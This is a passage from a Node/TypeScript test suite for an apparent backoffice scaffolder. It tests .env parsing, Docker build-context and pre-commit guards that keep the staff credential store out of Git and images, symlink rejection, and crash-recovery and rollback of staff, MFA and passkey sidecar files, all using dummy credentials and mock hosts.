    // 8. Bootstrap inline # comment stripping + legacy ad05d8e pending-owner journal migration & Docker build-context guard
    const boScaffoldMod = await import('../src/blueprints/backoffice-scaffold.ts')
    const bootDir = mkdtempSync(join(tmpdir(), 'eggy-boot-comment-legacy-'))
    try {
      mkdirSync(join(bootDir, 'scripts'), { recursive: true })
      mkdirSync(join(bootDir, 'custom-dir'), { recursive: true })
      const bootScript = join(bootDir, 'scripts', 'bootstrap-backoffice-owner.mjs')
      writeFileSync(
        bootScript,
        boScaffoldMod.buildBackofficeOwnerBootstrapScriptMjs({
          brandName: 'Acme',
          backofficeOrigin: 'https://backoffice.acme.example',
        }),
        'utf8'
      )
      writeFileSync(
        join(bootDir, '.env'),
        'BACKOFFICE_STAFF_STORE_PATH=custom-dir/staff.json # local custom store\n',
        'utf8'
      )
      // Unignored custom store with .dockerignore must fail closed
      writeFileSync(join(bootDir, '.dockerignore'), buildBackendDockerignoreContent(), 'utf8')
      assert.throws(() => {
        execFileSync(process.execPath, [bootScript, '--email', 'owner@acme.example'], {
          cwd: bootDir,
          stdio: 'pipe',
        })
      }, /does not exclude 'custom-dir\/staff\.json'/)

      // Exclude custom store in .dockerignore and verify inline # comment stripping in .env
      writeFileSync(
        join(bootDir, '.dockerignore'),
        buildBackendDockerignoreContent({ backofficeStaffStorePath: 'custom-dir/staff.json' }),
        'utf8'
      )
      const customStoreAbs = join(bootDir, 'custom-dir', 'staff.json')
      execFileSync(process.execPath, [bootScript, '--email', 'owner@acme.example'], {
        cwd: bootDir,
        stdio: 'pipe',
      })
      assert.equal(existsSync(customStoreAbs), true)
      assert.equal(existsSync(join(bootDir, 'custom-dir', 'staff.json # local custom store')), false)

      // 9. Verify sessionServer commits STAFF_STORE_PATH first and reconciles unspent recovery code hashes against sidecar receipts
      const sessionFiles = boScaffoldMod.buildRunnableBackofficeAppFiles({
        brandName: 'Acme',
        repoName: 'acme-app',
        description: 'Acme Backoffice',
        defaultTheme: 'dark',
        backofficeOrigin: 'https://backoffice.acme.example',
        prodOrigin: 'https://acme.example',
        shadcn: createDefaultShadcnConfiguration(),
      })
      const sessionServerSrc =
        sessionFiles.find(([p]) => p === 'apps/backoffice/lib/backoffice-session-server.ts')?.[1] || ''
      const staffRenameIdx = sessionServerSrc.indexOf('renameSync(staffTmp, STAFF_STORE_PATH)')
      const mfaRenameIdx = sessionServerSrc.indexOf('renameSync(mfaTmp, MFA_STATE_STORE_PATH)')
      const waRenameIdx = sessionServerSrc.indexOf('renameSync(waTmp, WEBAUTHN_STORE_PATH)')
      assert.ok(staffRenameIdx > 0 && mfaRenameIdx > staffRenameIdx && waRenameIdx > mfaRenameIdx)
      assert.ok(sessionServerSrc.includes('const hasUnspentCodeInStaff = liveAccount.recoveryCodeHashes.some('))
      assert.ok(sessionServerSrc.includes('assertStaffStoreExcludedFromDockerContext(WORKSPACE_ROOT, STAFF_STORE_PATH)'))

      // 10. Single-pass env parsing: quoted literal "data/staff # prod.json" in apps/backoffice/.env must NOT truncate on 2nd pass
      const hashBootDir = mkdtempSync(join(tmpdir(), 'eggy-boot-hash-path-'))
      try {
        mkdirSync(join(hashBootDir, 'scripts'), { recursive: true })
        mkdirSync(join(hashBootDir, 'apps', 'backoffice'), { recursive: true })
        mkdirSync(join(hashBootDir, 'data'), { recursive: true })
        const hashBootScript = join(hashBootDir, 'scripts', 'bootstrap-backoffice-owner.mjs')
        writeFileSync(
          hashBootScript,
          boScaffoldMod.buildBackofficeOwnerBootstrapScriptMjs({
            brandName: 'Acme',
            backofficeOrigin: 'https://backoffice.acme.example',
          }),
          'utf8'
        )
        writeFileSync(
          join(hashBootDir, 'apps', 'backoffice', '.env'),
          'BACKOFFICE_STAFF_STORE_PATH="data/staff # prod.json"\n',
          'utf8'
        )
        execFileSync(process.execPath, [hashBootScript, '--email', 'owner@acme.example'], {
          cwd: hashBootDir,
          stdio: 'pipe',
        })
        assert.equal(existsSync(join(hashBootDir, 'data', 'staff # prod.json')), true)
        assert.equal(existsSync(join(hashBootDir, 'data', 'staff')), false)

        // 10a. Unquoted BACKOFFICE_STAFF_STORE_PATH=data/staff.json#local truncates to data/staff.json and both Node & no-Node hooks reject staging it
        rmSync(join(hashBootDir, 'apps', 'backoffice', '.env'), { force: true })
        writeFileSync(
          join(hashBootDir, '.env'),
          'BACKOFFICE_STAFF_STORE_PATH=data/staff.json#local\n',
          'utf8'
        )
        execFileSync(process.execPath, [hashBootScript, '--email', 'owner@acme.example'], {
          cwd: hashBootDir,
          stdio: 'pipe',
        })
        assert.equal(existsSync(join(hashBootDir, 'data', 'staff.json')), true)
        assert.equal(existsSync(join(hashBootDir, 'data', 'staff.json#local')), false)
        mkdirSync(join(hashBootDir, '.githooks'), { recursive: true })
        const hashHookPath = join(hashBootDir, '.githooks', 'pre-commit')
        writeFileSync(hashHookPath, buildPreCommitHookContent(['main', 'dev']), 'utf8')
        chmodSync(hashHookPath, 0o755)
        execFileSync('git', ['init', '-b', 'feat/hash-comment'], { cwd: hashBootDir, stdio: 'pipe' })
        execFileSync('git', ['config', 'user.email', 'test@eggy.example'], { cwd: hashBootDir, stdio: 'pipe' })
        execFileSync('git', ['config', 'user.name', 'Eggy Test'], { cwd: hashBootDir, stdio: 'pipe' })
        execFileSync('git', ['add', '-f', 'data/staff.json'], { cwd: hashBootDir, stdio: 'pipe' })
        assert.throws(() => {
          execFileSync(hashHookPath, [], {
            cwd: hashBootDir,
            stdio: 'pipe',
            env: { ...process.env, EGGY_VERIFIERS_ALREADY_RAN: '1' },
          })
        }, /refusing to commit configured BACKOFFICE_STAFF_STORE_PATH/)
        if (process.platform !== 'win32') {
          assert.throws(() => {
            execFileSync(hashHookPath, [], {
              cwd: hashBootDir,
              stdio: 'pipe',
              env: { PATH: noNodePath, HOME: process.env.HOME || hashBootDir, EGGY_VERIFIERS_ALREADY_RAN: '1' },
            })
          }, /refusing to commit configured BACKOFFICE_STAFF_STORE_PATH/)

          // Escaped double-quote in BACKOFFICE_STAFF_STORE_PATH="data/staff\".json" keeps literal backslash matching dotenv/@next/env in bootstrap, Node hook, no-Node hook, verify-security.mjs, and .dockerignore builder, and ./!data in .dockerignore fails closed
          writeFileSync(
            join(hashBootDir, '.env'),
            'BACKOFFICE_STAFF_STORE_PATH="data/staff.json" # quoted\n',
            'utf8'
          )
          writeFileSync(join(hashBootDir, 'Dockerfile'), 'FROM node:24-alpine\n', 'utf8')
          writeFileSync(join(hashBootDir, '.dockerignore'), 'data\n./!data\n', 'utf8')
          assert.throws(() => {
            execFileSync(process.execPath, [hashBootScript, '--email', 'owner@acme.example'], {
              cwd: hashBootDir,
              stdio: 'pipe',
            })
          }, /does not exclude/)
          rmSync(join(hashBootDir, 'Dockerfile'), { force: true })
          rmSync(join(hashBootDir, '.dockerignore'), { force: true })
          writeFileSync(
            join(hashBootDir, '.env'),
            'BACKOFFICE_STAFF_STORE_PATH="data/staff\\".json" # quoted\n',
            'utf8'
          )
          execFileSync(process.execPath, [hashBootScript, '--email', 'owner@acme.example'], {
            cwd: hashBootDir,
            stdio: 'pipe',
          })
          assert.equal(existsSync(join(hashBootDir, 'data', 'staff\\".json')), true)
          execFileSync('git', ['reset'], { cwd: hashBootDir, stdio: 'pipe' })
          execFileSync('git', ['add', '-f', 'data/staff\\".json'], { cwd: hashBootDir, stdio: 'pipe' })
          assert.throws(() => {
            execFileSync(hashHookPath, [], {
              cwd: hashBootDir,
              stdio: 'pipe',
              env: { ...process.env, EGGY_VERIFIERS_ALREADY_RAN: '1' },
            })
          }, /refusing to commit configured BACKOFFICE_STAFF_STORE_PATH/)
          assert.throws(() => {
            execFileSync(hashHookPath, [], {
              cwd: hashBootDir,
              stdio: 'pipe',
              env: { PATH: noNodePath, HOME: process.env.HOME || hashBootDir, EGGY_VERIFIERS_ALREADY_RAN: '1' },
            })
          }, /refusing to commit configured BACKOFFICE_STAFF_STORE_PATH/)
          const hashVerifySecPath = join(hashBootDir, 'scripts', 'verify-security.mjs')
          writeFileSync(hashVerifySecPath, buildVerifySecurityScriptMjs('demo-app'), 'utf8')
          assert.throws(() => {
            execFileSync(process.execPath, [hashVerifySecPath], { cwd: hashBootDir, stdio: 'pipe' })
          }, /data\/staff\\"\.json: local runtime staff\/session\/telemetry store must never be tracked in Git/)
          assert.throws(
            () => buildBackendDockerignoreContent({ backofficeStaffStorePath: '"data/staff\\".json"' }),
            /contains characters that cannot be safely represented in \.dockerignore/
          )
          writeFileSync(
            join(hashBootDir, '.env'),
            'BACKOFFICE_STAFF_STORE_PATH="private\\nstaff.json"\n',
            'utf8'
          )
          assert.throws(() => {
            execFileSync(hashHookPath, [], {
              cwd: hashBootDir,
              stdio: 'pipe',
              env: { ...process.env, EGGY_VERIFIERS_ALREADY_RAN: '1' },
            })
          }, /line-break escape sequences/)
          assert.throws(() => {
            execFileSync(hashHookPath, [], {
              cwd: hashBootDir,
              stdio: 'pipe',
              env: { PATH: noNodePath, HOME: process.env.HOME || hashBootDir, EGGY_VERIFIERS_ALREADY_RAN: '1' },
            })
          }, /line-break escape sequences/)
        }
        rmSync(join(hashBootDir, '.env'), { force: true })
        writeFileSync(
          join(hashBootDir, 'apps', 'backoffice', '.env'),
          'BACKOFFICE_STAFF_STORE_PATH="data/staff # prod.json"\n',
          'utf8'
        )

        // 10b. Bootstrap readDotEnv must NEVER load inactive-environment Upstash credentials (neither dev<-prod nor prod<-dev)
        writeFileSync(
          join(hashBootDir, '.env.production'),
          'UPSTASH_REDIS_REST_URL=http://127.0.0.1:1\nUPSTASH_REDIS_REST_TOKEN=wrong-prod-tok\n',
          'utf8'
        )
        writeFileSync(
          join(hashBootDir, 'apps', 'backoffice', '.env.production'),
          'UPSTASH_REDIS_REST_URL=http://127.0.0.1:1\nUPSTASH_REDIS_REST_TOKEN=wrong-prod-app-tok\n',
          'utf8'
        )
        execFileSync(process.execPath, [hashBootScript, '--email', 'owner@acme.example'], {
          cwd: hashBootDir,
          stdio: 'pipe',
          env: {
            ...process.env,
            NODE_ENV: 'development',
            UPSTASH_REDIS_REST_URL: '',
            UPSTASH_REDIS_REST_TOKEN: '',
          },
        })
        rmSync(join(hashBootDir, '.env.production'), { force: true })
        rmSync(join(hashBootDir, 'apps', 'backoffice', '.env.production'), { force: true })
        writeFileSync(
          join(hashBootDir, '.env.development'),
          'UPSTASH_REDIS_REST_URL=http://127.0.0.1:1\nUPSTASH_REDIS_REST_TOKEN=wrong-dev-tok\n',
          'utf8'
        )
        writeFileSync(
          join(hashBootDir, 'apps', 'backoffice', '.env.development'),
          'UPSTASH_REDIS_REST_URL=http://127.0.0.1:1\nUPSTASH_REDIS_REST_TOKEN=wrong-dev-app-tok\n',
          'utf8'
        )
        execFileSync(process.execPath, [hashBootScript, '--production', '--email', 'owner@acme.example'], {
          cwd: hashBootDir,
          stdio: 'pipe',
          env: {
            ...process.env,
            NODE_ENV: 'production',
            UPSTASH_REDIS_REST_URL: '',
            UPSTASH_REDIS_REST_TOKEN: '',
          },
        })
        rmSync(join(hashBootDir, '.env.development'), { force: true })
        rmSync(join(hashBootDir, 'apps', 'backoffice', '.env.development'), { force: true })

        // 11. Leaf symlink inside Docker build context pointing outside must be rejected by both bootstrap and verify-security.mjs
        const outsideDir = mkdtempSync(join(tmpdir(), 'eggy-outside-store-'))
        try {
          const outsideTarget = join(outsideDir, 'real-staff.json')
          writeFileSync(outsideTarget, JSON.stringify({ staff: [] }), 'utf8')
          const symlinkStore = join(hashBootDir, 'data', 'link.json')
          symlinkSync(outsideTarget, symlinkStore)
          writeFileSync(join(hashBootDir, '.dockerignore'), buildBackendDockerignoreContent(), 'utf8')
          writeFileSync(
            join(hashBootDir, 'apps', 'backoffice', '.env'),
            'BACKOFFICE_STAFF_STORE_PATH=data/link.json\n',
            'utf8'
          )
          assert.throws(() => {
            execFileSync(process.execPath, [hashBootScript, '--email', 'owner@acme.example'], {
              cwd: hashBootDir,
              stdio: 'pipe',
            })
          }, /symbolic link inside the Docker build context/)

          const verifySecPath = join(hashBootDir, 'scripts', 'verify-security.mjs')
          writeFileSync(verifySecPath, buildVerifySecurityScriptMjs('demo-app'), 'utf8')
          assert.throws(() => {
            execFileSync(process.execPath, [verifySecPath], {
              cwd: hashBootDir,
              stdio: 'pipe',
            })
          }, /symbolic link inside the Docker build context/)
        } finally {
          rmSync(outsideDir, { recursive: true, force: true })
        }
      } finally {
        rmSync(hashBootDir, { recursive: true, force: true })
      }

      // 12. No-Node POSIX sh pre-commit fallback must block staging a symlink target referenced by BACKOFFICE_STAFF_STORE_PATH
      if (process.platform !== 'win32') {
        const symRepoDir = mkdtempSync(join(tmpdir(), 'eggy-hook-sym-target-'))
        try {
          execFileSync('git', ['init', '-b', 'feat/test-sym'], { cwd: symRepoDir, stdio: 'pipe' })
          mkdirSync(join(symRepoDir, 'data'), { recursive: true })
          mkdirSync(join(symRepoDir, 'real-store'), { recursive: true })
          const symHook = join(symRepoDir, 'pre-commit')
          writeFileSync(symHook, buildPreCommitHookContent(['main', 'dev', 'hotfix', 'release']), { mode: 0o755 })
          writeFileSync(join(symRepoDir, 'real-store', 'target.json'), '{"staff":[]}\n', 'utf8')
          symlinkSync('../real-store/target.json', join(symRepoDir, 'data', 'link.json'))
          execFileSync('git', ['add', '-f', 'real-store/target.json'], { cwd: symRepoDir, stdio: 'pipe' })
          assert.throws(() => {
            execFileSync(symHook, [], {
              cwd: symRepoDir,
              stdio: 'pipe',
              env: {
                PATH: noNodePath,
                HOME: process.env.HOME || symRepoDir,
                BACKOFFICE_STAFF_STORE_PATH: 'data/link.json',
                EGGY_VERIFIERS_ALREADY_RAN: '1',
              },
            })
          }, /refusing to commit configured BACKOFFICE_STAFF_STORE_PATH/)
        } finally {
          rmSync(symRepoDir, { recursive: true, force: true })
        }
      }

      // 13. Behavioral sidecar failure rollback & idempotent removeStaffMember retry in emitted backoffice-session-server.ts
      const sessDir = mkdtempSync(join(tmpdir(), 'eggy-session-rollback-'))
      try {
        const { pathToFileURL } = await import('node:url')
        const bodyStartIdx = sessionServerSrc.indexOf('export const BACKOFFICE_SESSION_COOKIE')
        assert.ok(bodyStartIdx > 0, 'sessionServerSrc must export BACKOFFICE_SESSION_COOKIE')
        const stubbedSessionSrc =
          `import { spawnSync } from 'node:child_process'\n` +
          `import { createHash, createHmac, createPublicKey, randomBytes, randomUUID, timingSafeEqual, verify as verifyCryptoSignature } from 'node:crypto'\n` +
          `import { resolveMx as dnsResolveMx } from 'node:dns/promises'\n` +
          `import { chmodSync, closeSync, constants as fsConstants, existsSync, lstatSync, mkdirSync, openSync, readFileSync, readlinkSync, realpathSync, renameSync as rawRenameSync, statSync, statfsSync, unlinkSync, writeFileSync } from 'node:fs'\n` +
          `import { createServer as createNetServer } from 'node:net'\n` +
          `const renameSync = (src: string, dest: string) => {\n` +
          `  if (process.env.TEST_FAIL_WEBAUTHN_RENAME === '1' && dest.endsWith('.webauthn.json')) {\n` +
          `    throw Object.assign(new Error('Injected WebAuthn sidecar rename failure'), { code: 'EIO' })\n` +
          `  }\n` +
          `  return rawRenameSync(src, dest)\n` +
          `}\n` +
          `import { hostname } from 'node:os'\n` +
          `import { basename, dirname, isAbsolute, join, relative, resolve } from 'node:path'\n` +
          `const cache = <T extends (...args: any[]) => any>(fn: T): T => fn\n` +
          `const cookies = async () => ({ get: (name: string) => (name === 'bo_session' && process.env.TEST_BO_SESSION_TOKEN ? { value: process.env.TEST_BO_SESSION_TOKEN } : undefined), set: () => {}, delete: () => {} })\n` +
          `const NextResponse = { json: (body: unknown, init?: { status?: number }) => ({ body, status: init?.status ?? 200 }) }\n` +
          `const generateNumericOtpCode = () => '123456'\n` +
          `const generateRecoveryCodes = () => ['AAAA-BBBB', 'CCCC-DDDD']\n` +
          `const generateTotpSecretHex = () => '0123456789abcdef0123456789abcdef01234567'\n` +
          `const hashPasswordScrypt = (pw: string) => 'scrypt$16384$8$1$00112233445566778899aabbccddeeff$' + Buffer.from(pw).toString('hex').padEnd(128, '0').slice(0, 128)\n` +
          `const hashRecoveryCode = (c: string) => createHash('sha256').update(c).digest('hex')\n` +
          `const isSameOriginRequest = () => true\n` +
          `const signHmacSessionToken = (sid: string) => 'test_sid:' + sid\n` +
          `const verifyHmacSessionToken = (tok: string) => (tok.startsWith('test_sid:') ? tok.slice('test_sid:'.length) : null)\n` +
          `const verifyPasswordScrypt = (pw: string, hash: string) => (hash.startsWith('scrypt$16384$8$1$staleenv') ? pw === 'StaleEnvPass!1234' : pw !== 'StaleEnvPass!1234')\n` +
          `let stubTotpStep = 1000\n` +
          `const verifyTotpCode = (opts?: { code?: string; lastUsedStep?: number | null }) => { if (opts?.code === '000000') return { valid: false, matchedStep: null }; const step = opts?.code === '654321' ? stubTotpStep : (stubTotpStep += 1); if (typeof opts?.lastUsedStep === 'number' && step <= opts.lastUsedStep) return { valid: false, matchedStep: null, replayBlocked: true }; return { valid: true, matchedStep: step } }\n` +
          `const createInitialBackofficeSnapshot = () => ({ staff: [], users: [], cookies: [], cookieSessions: [], cookieReceipts: [], emails: [], alerts: [], watchdogServices: [], tickets: [], incidents: [], audits: [], notifications: [] } as any)\n` +
          `type BackofficeActiveSessionCookieRow = any\n` +
          `type BackofficeAuditRow = any\n` +
          `type BackofficeCookieConsentRow = any\n` +
          `type BackofficeCookieReceiptRow = any\n` +
          `type BackofficeEmailRow = any\n` +
          `type BackofficeSnapshot = any\n` +
          `type BackofficeStaffRow = any\n` +
          `type BackofficeThirdPartyAlertRow = any\n` +
          `type BackofficeThirdPartyWatchdogRow = any\n` +
          `type BackofficeUserRow = any\n` +
          `type BackofficeViewer = any\n` +
          `type PhoneOtpChannel = 'whatsapp' | 'telegram' | 'sms'\n` +
          `type StaffRole = 'superadmin' | 'admin' | 'support' | 'readonly'\n` +
          `const resolveBackofficeOrigin = () => 'https://backoffice.acme.example'\n` +
          `const SITE_NAME = 'Acme Backoffice'\n` +
          `void dnsResolveMx; void createHmac; void createPublicKey; void timingSafeEqual; void verifyCryptoSignature; void cookies; void NextResponse; void generateNumericOtpCode; void generateRecoveryCodes; void generateTotpSecretHex; void hashRecoveryCode; void isSameOriginRequest; void signHmacSessionToken; void verifyHmacSessionToken; void verifyPasswordScrypt; void verifyTotpCode; void createInitialBackofficeSnapshot; void resolveBackofficeOrigin\n` +
          sessionServerSrc.slice(bodyStartIdx)
        const tempSessionTs = join(sessDir, 'session-server-harness.ts')
        writeFileSync(tempSessionTs, stubbedSessionSrc, 'utf8')
        const customStorePath = join(sessDir, 'staff-store.json')
        const mfaDirObstacle = `${customStorePath}.mfa.json`
        const waDirObstacle = `${customStorePath}.webauthn.json`
        const seedOwner = {
          id: 'bo_owner_01',
          name: 'Owner',
          username: 'owner',
          email: 'owner@acme.example',
          role: 'superadmin',
          passwordHash:
            'scrypt$16384$8$1$00112233445566778899aabbccddeeff$11223344556677889900aabbccddeeff11223344556677889900aabbccddeeff11223344556677889900aabbccddeeff11223344556677889900aabbccddeeff',
          mustChangePassword: false,
          totpEnabled: true,
          totpIssuer: 'Acme Backoffice',
          totpSecretHex: '0123456789abcdef0123456789abcdef01234567',
          recoveryCodeHashes: [],
          passkeys: [],
          phoneE164: '',
          verifiedPhoneChannels: [],
          createdAt: '2026-01-01T00:00:00.000Z',
          updatedAt: '2026-01-01T00:00:00.000Z',
        }
        const seedSupport = {
          ...seedOwner,
          id: 'bo_staff_02',
          name: 'Support',
          username: 'support',
          email: 'support@acme.example',
          role: 'support',
        }
        writeFileSync(
          customStorePath,
          JSON.stringify({ staff: [seedOwner, seedSupport], removedStaffIds: [] }),
          'utf8'
        )
        // Seed a valid WebAuthn sidecar keyed by staffId; leave MFA sidecar absent
        writeFileSync(
          waDirObstacle,
          JSON.stringify({
            bo_staff_02: [
              {
                id: 'cred_initial',
                credentialId: 'cred_initial',
                label: 'Laptop',
                publicKeySpkiBase64: 'abc',
                counter: 0,
                createdAt: '2026-01-01T00:00:00.000Z',
              },
            ],
          }),
          'utf8'
        )

        const prevStoreEnv = process.env.BACKOFFICE_STAFF_STORE_PATH
        const prevOwnerEmail = process.env.BACKOFFICE_OWNER_EMAIL
        const prevOwnerHash = process.env.BACKOFFICE_OWNER_PASSWORD_HASH
        const prevFailWa = process.env.TEST_FAIL_WEBAUTHN_RENAME
        process.env.BACKOFFICE_STAFF_STORE_PATH = customStorePath
        process.env.BACKOFFICE_OWNER_EMAIL = 'owner@acme.example'
        process.env.BACKOFFICE_OWNER_PASSWORD_HASH = seedOwner.passwordHash
        delete process.env.TEST_FAIL_WEBAUTHN_RENAME
        try {
          const sessMod = (await import(pathToFileURL(tempSessionTs).href)) as {
            inviteStaffMember: (
              input: { name: string; email: string; role: string },
              actorEmail: string,
              actorRole?: string
            ) => Promise<{ staff: { id: string; email: string } }>
            removeStaffMember: (id: string, actorEmail: string, actorRole?: string) => Promise<void>
          }
          const inviteRes = await sessMod.inviteStaffMember(
            {
              name: 'Analyst',
              email: 'analyst@acme.example',
              role: 'readonly',
            },
            'owner@acme.example',
            'superadmin'
          )
          assert.equal(inviteRes.staff.email, 'analyst@acme.example', 'inviteStaffMember must skip unchanged MFA sidecar rename')
          assert.equal(existsSync(mfaDirObstacle), false, 'inviteStaffMember must not create unchanged MFA sidecar')

          const beforeRemoveRaw = readFileSync(customStorePath, 'utf8')
          process.env.TEST_FAIL_WEBAUTHN_RENAME = '1'
          await assert.rejects(
            () => sessMod.removeStaffMember('bo_staff_02', 'owner@acme.example', 'superadmin'),
            (err: unknown) =>
              err instanceof Error &&
              /Durable staff storage/.test(err.message) &&
              err.cause instanceof Error &&
              err.cause.message === 'Injected WebAuthn sidecar rename failure'
          )
          delete process.env.TEST_FAIL_WEBAUTHN_RENAME
          const afterRollback = JSON.parse(readFileSync(customStorePath, 'utf8')) as {
            staff: Array<{ id: string }>
            removedStaffIds?: string[]
          }
          assert.equal(
            afterRollback.staff.some((s) => s.id === 'bo_staff_02'),
            true,
            'STAFF_STORE_PATH must be rolled back to include bo_staff_02 after WebAuthn sidecar failure'
          )
          assert.equal(JSON.parse(beforeRemoveRaw).staff.length, afterRollback.staff.length)

          // Simulate process crash between STAFF_STORE_PATH commit (bo_staff_02 in removedStaffIds) and WEBAUTHN_STORE_PATH prune
          writeFileSync(
            customStorePath,
            JSON.stringify({
              staff: afterRollback.staff.filter((s) => s.id !== 'bo_staff_02'),
              removedStaffIds: ['bo_staff_02'],
            }),
            'utf8'
          )
          writeFileSync(
            waDirObstacle,
            JSON.stringify({
              bo_staff_02: [
                {
                  id: 'cred_orphaned',
                  credentialId: 'cred_orphaned',
                  label: 'Orphaned Key',
                  publicKeySpkiBase64: 'abc',
                  counter: 0,
                  createdAt: '2026-01-01T00:00:00.000Z',
                },
              ],
            }),
            'utf8'
          )
          const prevCwdForCrash = process.cwd()
          process.chdir(sessDir)
          try {
            const restartedSessMod = (await import(`${pathToFileURL(tempSessionTs).href}?afterCrash=1`)) as {
              ensureStaffStateHydrated: () => Promise<void>
              inviteStaffMember: (
                input: { name: string; email: string; role: string },
                actorEmail: string,
                actorRole?: string
              ) => Promise<{ staff: { id: string; email: string } }>
              removeStaffMember: (id: string, actorEmail: string, actorRole?: string) => Promise<void>
              markBackofficePasswordResetTokenUsed: (jti: string) => Promise<void>
            }
            await restartedSessMod.removeStaffMember('bo_staff_02', 'owner@acme.example', 'superadmin')
            const prunedWa = JSON.parse(readFileSync(waDirObstacle, 'utf8')) as Record<string, unknown>
            assert.equal(Object.prototype.hasOwnProperty.call(prunedWa, 'bo_staff_02'), false, 'orphaned WebAuthn credential must be pruned on retry')

            // 14. Pending bootstrap commit marker must be reconciled before runtime writes/hydration (and fail closed when diverged)
            const commitMarkerPath = `${customStorePath}.commit.json`
            const ownerEnvPath = join(sessDir, '.env.backoffice-owner.local')
            const committedStaffRaw = `${JSON.stringify(
              {
                staff: [
                  {
                    ...seedOwner,
                    id: 'bo_owner_02',
                    email: 'successor@acme.example',
                  },
                ],
                removedStaffIds: ['bo_owner_01', 'bo_staff_02'],
                revokedStaffBefore: { bo_owner_01: 1700000000000 },
                revokedSessionIds: [],
                consumedMfaChallenges: {},
                consumedRecoveryReceipts: {},
                usedPasswordResetJtis: {},
              },
              null,
              2
            )}\n`
            const committedMfaRaw = `${JSON.stringify(
              {
                consumedMfaChallenges: { chal_committed: Date.now() + 60_000 },
                consumedRecoveryReceipts: {},
                usedPasswordResetJtis: {},
              },
              null,
              2
            )}\n`
            const committedWaRaw = `${JSON.stringify({}, null, 2)}\n`
            const committedOwnerEnvRaw = 'BACKOFFICE_OWNER_EMAIL=successor@acme.example\n'
            writeFileSync(customStorePath, committedStaffRaw, 'utf8')
            writeFileSync(
              waDirObstacle,
              JSON.stringify({ bo_owner_01: [{ id: 'cred_old', credentialId: 'cred_old' }] }),
              'utf8'
            )
            writeFileSync(
              commitMarkerPath,
              JSON.stringify({
                staffRaw: committedStaffRaw,
                mfaRaw: committedMfaRaw,
                ownerEnvRaw: committedOwnerEnvRaw,
                webauthnRaw: committedWaRaw,
                prunedStaffIds: ['bo_owner_01'],
                prevStaffRaw: readFileSync(customStorePath, 'utf8') + '/*prev*/',
                prevMfaRaw: null,
                prevOwnerEnvRaw: null,
                prevWebauthnRaw: readFileSync(waDirObstacle, 'utf8'),
              }),
              'utf8'
            )
            await restartedSessMod.markBackofficePasswordResetTokenUsed('jti_after_commit_marker')
            assert.equal(
              existsSync(commitMarkerPath),
              false,
              'runtime write must recover and clear pending bootstrap commit marker before mutating staff store'
            )
            assert.equal(
              readFileSync(ownerEnvPath, 'utf8'),
              committedOwnerEnvRaw,
              'pending bootstrap owner env file must be rolled forward during runtime recovery'
            )
            const reconciledWa = JSON.parse(readFileSync(waDirObstacle, 'utf8')) as Record<string, unknown>
            assert.equal(
              Object.prototype.hasOwnProperty.call(reconciledWa, 'bo_owner_01'),
              false,
              'retired owner passkey sidecar entry must be pruned during runtime commit-marker recovery'
            )

            // Unreadable/corrupted commit marker must fail closed on both hydration and runtime writes
            writeFileSync(commitMarkerPath, '{not-valid-json', 'utf8')
            await assert.rejects(
              () => restartedSessMod.ensureStaffStateHydrated(),
              /ERR_PENDING_BOOTSTRAP_MARKER_UNREADABLE/
            )
            await assert.rejects(
              () => restartedSessMod.markBackofficePasswordResetTokenUsed('jti_blocked'),
              /ERR_PENDING_BOOTSTRAP_MARKER_UNREADABLE/
            )
            rmSync(commitMarkerPath, { force: true })

            // 14b. Roll-forward commit marker restores missing required WebAuthn sidecar before clearing marker
            const preservedWaPayload = `${JSON.stringify(
              {
                bo_owner_02: [
                  {
                    id: 'cred_keep_owner2',
                    credentialId: 'cred_keep_owner2',
                    label: 'Owner Passkey',
                    publicKeySpkiBase64: 'abc',
                    counter: 1,
                    createdAt: '2026-01-01T00:00:00.000Z',
                  },
                ],
              },
              null,
              2
            )}\n`
            rmSync(waDirObstacle, { force: true })
            writeFileSync(customStorePath, committedStaffRaw, 'utf8')
            writeFileSync(
              commitMarkerPath,
              JSON.stringify({
                staffRaw: committedStaffRaw,
                mfaRaw: committedMfaRaw,
                ownerEnvRaw: committedOwnerEnvRaw,
                webauthnRaw: null,
                prunedStaffIds: [],
                prevStaffRaw: `${committedStaffRaw}/*prev*/`,
                prevMfaRaw: null,
                prevOwnerEnvRaw: null,
                prevWebauthnRaw: preservedWaPayload,
              }),
              'utf8'
            )
            await restartedSessMod.ensureStaffStateHydrated()
            assert.equal(
              existsSync(commitMarkerPath),
              false,
              'commit marker must be cleared only after restoring missing required WebAuthn sidecar'
            )
            assert.equal(
              readFileSync(waDirObstacle, 'utf8'),
              preservedWaPayload,
              'missing required WebAuthn sidecar must be restored from expectedPostWa during roll-forward'
            )

            // 14c. Redis hydration evicts env-seeded bo_owner_01 placeholder when Redis holds rotated bo_owner_02 (CWE-287)
            const prevUpstashUrl = process.env.UPSTASH_REDIS_REST_URL
            const prevUpstashToken = process.env.UPSTASH_REDIS_REST_TOKEN
            const prevOwnerIdEnv = process.env.BACKOFFICE_OWNER_ID
            const prevFetch = globalThis.fetch
            const isolatedRedisStore = join(sessDir, 'nonexistent-redis-cold-start.json')
            process.env.BACKOFFICE_STAFF_STORE_PATH = isolatedRedisStore
            process.env.BACKOFFICE_OWNER_EMAIL = 'owner@acme.example'
            process.env.BACKOFFICE_OWNER_PASSWORD_HASH = seedOwner.passwordHash
            delete process.env.BACKOFFICE_OWNER_ID
            process.env.UPSTASH_REDIS_REST_URL = 'https://mock-upstash.acme.example'
            process.env.UPSTASH_REDIS_REST_TOKEN = 'test-token-123'
            globalThis.fetch = (async () =>
              new Response(
                JSON.stringify([
                  {
                    result: [
                      'bo_owner_02',
                      JSON.stringify({
                        ...seedOwner,
                        id: 'bo_owner_02',
                        email: 'owner@acme.example',
                        totpEnabled: true,
                        mustChangePassword: false,
                      }),
                    ],
                  },
                  { result: [] },
                  { result: [] },
                  { result: [] },
                  { result: null },
                  { result: [] },
                ]),
                { status: 200, headers: { 'content-type': 'application/json' } }
              )) as typeof fetch
            try {
              const redisHydrateMod = (await import(`${pathToFileURL(tempSessionTs).href}?redisOwnerEvict=1`)) as {
                ensureStaffStateHydrated: () => Promise<void>
                getStaffAccountByEmail: (email: string) => { id: string; totpEnabled: boolean } | null
              }
              await redisHydrateMod.ensureStaffStateHydrated()
              const hydratedOwner = redisHydrateMod.getStaffAccountByEmail('owner@acme.example')
              assert.equal(hydratedOwner?.id, 'bo_owner_02', 'Redis owner bo_owner_02 must evict env-seeded bo_owner_01 placeholder')
              assert.equal(hydratedOwner?.totpEnabled, true, 'Redis owner totpEnabled=true must not be bypassed by env-seeded placeholder')

              // Custom-ID env-seeded superadmin with different email must also be discarded once Redis holds the owner
